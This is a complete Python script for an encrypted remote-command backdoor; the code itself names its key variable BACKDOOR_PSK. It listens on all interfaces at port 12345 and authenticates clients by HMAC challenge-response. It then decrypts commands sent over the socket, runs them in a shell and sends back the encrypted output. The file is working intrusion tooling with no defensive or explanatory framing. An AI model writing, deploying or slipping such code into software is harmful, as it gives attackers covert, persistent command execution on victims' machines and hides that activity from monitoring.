import base64
import hashlib
import hmac
import os
import secrets
import socket
import struct
import subprocess

from cryptography.fernet import Fernet, InvalidToken

#Configure the server.
HOST = "0.0.0.0"
PORT = 12345
PSK_ENV_VAR = "BACKDOOR_PSK"
NONCE_SIZE = 32
AUTH_TAG_SIZE = hashlib.sha256().digest_size
AUTH_TIMEOUT_SECONDS = 10
MAX_ENCRYPTED_MESSAGE_SIZE = 4096


def load_psk() -> bytes:
    """Load the pre-shared key without storing it in source control."""
    psk = os.environ.get(PSK_ENV_VAR)
    if not psk:
        raise RuntimeError(f"Set the {PSK_ENV_VAR} environment variable before starting the server.")
    if len(psk) < 16:
        raise RuntimeError(f"{PSK_ENV_VAR} must contain at least 16 characters.")
    return psk.encode("utf-8")


def fernet_from_psk(psk: bytes) -> Fernet:
    """Derive Fernet's required URL-safe key format from the shared PSK."""
    key = base64.urlsafe_b64encode(hashlib.sha256(psk).digest())
    return Fernet(key)


def recv_exact(sock: socket.socket, size: int) -> bytes:
    """Receive exactly size bytes or fail if the peer disconnects."""
    received = bytearray()
    while len(received) < size:
        chunk = sock.recv(size - len(received))
        if not chunk:
            raise ConnectionError("Client disconnected during authentication.")
        received.extend(chunk)
    return bytes(received)


def main() -> None:
    try:
        psk = load_psk()
    except RuntimeError as error:
        raise SystemExit(error) from error
    fernet = fernet_from_psk(psk)

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server_socket:
        server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server_socket.bind((HOST, PORT))
        server_socket.listen(1)
        print(f"Server listening on {HOST}:{PORT}...")

        while True:
            client_socket, address = server_socket.accept()
            print(f"Connection from {address}")

            with client_socket:
                client_socket.settimeout(AUTH_TIMEOUT_SECONDS)
                try:
                    # A fresh nonce prevents replay of a captured authentication value.
                    nonce = secrets.token_bytes(NONCE_SIZE)
                    client_socket.sendall(nonce)
                    received_tag = recv_exact(client_socket, AUTH_TAG_SIZE)
                    expected_tag = hmac.new(psk, nonce, hashlib.sha256).digest()

                    if not hmac.compare_digest(received_tag, expected_tag):
                        client_socket.sendall(b"NO")
                        print(f"Authentication failed for {address}")
                        continue

                    client_socket.sendall(b"OK")
                    while True:
                        encrypted_command_size = struct.unpack("!I", recv_exact(client_socket, 4))[0]
                        if encrypted_command_size > MAX_ENCRYPTED_MESSAGE_SIZE:
                            raise ValueError("Encrypted command exceeds the size limit.")

                        encrypted_command = recv_exact(client_socket, encrypted_command_size)
                        command = fernet.decrypt(encrypted_command).decode("utf-8")

                        if not command:
                            break

                        output = subprocess.run(command, shell=True, capture_output=True, text=True)

                        encrypted_stdout = fernet.encrypt(output.stdout.encode("utf-8"))
                        client_socket.sendall(struct.pack("!I", len(encrypted_stdout)) + encrypted_stdout)

                        encrypted_stderr = fernet.encrypt(output.stderr.encode("utf-8"))
                        client_socket.sendall(struct.pack("!I", len(encrypted_stderr)) + encrypted_stderr)

                except InvalidToken:
                    print(f"Encrypted message from {address} could not be verified or decrypted.")
                except (ConnectionError, OSError, UnicodeDecodeError, ValueError) as error:
                    print(f"Connection with {address} ended: {error}")


if __name__ == "__main__":
    main()
